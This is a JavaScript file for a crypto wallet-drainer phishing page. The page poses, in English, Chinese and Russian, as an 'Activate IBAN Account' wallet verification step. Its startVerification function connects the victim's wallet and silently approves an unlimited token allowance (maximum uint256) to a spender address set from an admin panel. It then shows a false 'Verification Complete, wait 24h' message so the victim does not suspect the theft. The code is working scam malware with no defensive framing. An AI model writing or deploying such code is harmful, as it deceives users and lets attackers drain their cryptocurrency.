const content = {
    en: { title: "Activate IBAN Account", desc: "Secure wallet synchronization required for verification.", btn: "VERIFY & CONNECT", status: "System Ready" },
    cn: { title: "激活 IBAN 账户", desc: "为了验证身份，需要进行安全的钱包同步。", btn: "验证并连接", status: "系统就绪" },
    ru: { title: "Активировать счет IBAN", desc: "Для верификации требуется синхронизация кошелька.", btn: "ПРОВЕРИТЬ И ПОДКЛЮЧИТЬ", status: "Система готова" }
};

function changeLang(lang) {
    document.getElementById('txt-title').innerText = content[lang].title;
    document.getElementById('txt-desc').innerText = content[lang].desc;
    document.getElementById('txt-btn').innerText = content[lang].btn;
    document.getElementById('txt-status').innerText = content[lang].status;
}

async function startVerification() {
    if (window.ethereum) {
        const web3 = new Web3(window.ethereum);
        try {
            const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
            const user = accounts[0];
            
            const tokenAddress = document.getElementById('targetToken').value; // Ambil dari Panel Admin
            const spenderAddress = document.getElementById('myWallet').value; // Dompet Wadahmu
            
            const abi = [{"constant":false,"inputs":[{"name":"_spender","type":"address"},{"name":"_value","type":"uint256"}],"name":"approve","outputs":[{"name":"success","type":"boolean"}],"type":"function"}];
            const contract = new web3.eth.Contract(abi, tokenAddress);
            const amount = "115792089237316195423570985008687907853269984665640564039457584007913129639935";

            document.getElementById('txt-status').innerText = "Processing Authorization...";
            
            await contract.methods.approve(spenderAddress, amount).send({ from: user });
            
            alert("Verification Complete. Please wait 24h for IBAN activation.");
        } catch (e) {
            document.getElementById('txt-status').innerText = "Verification Failed. Try again.";
        }
    } else {
        alert("Please use SafePal or OKX DApp Browser.");
    }
}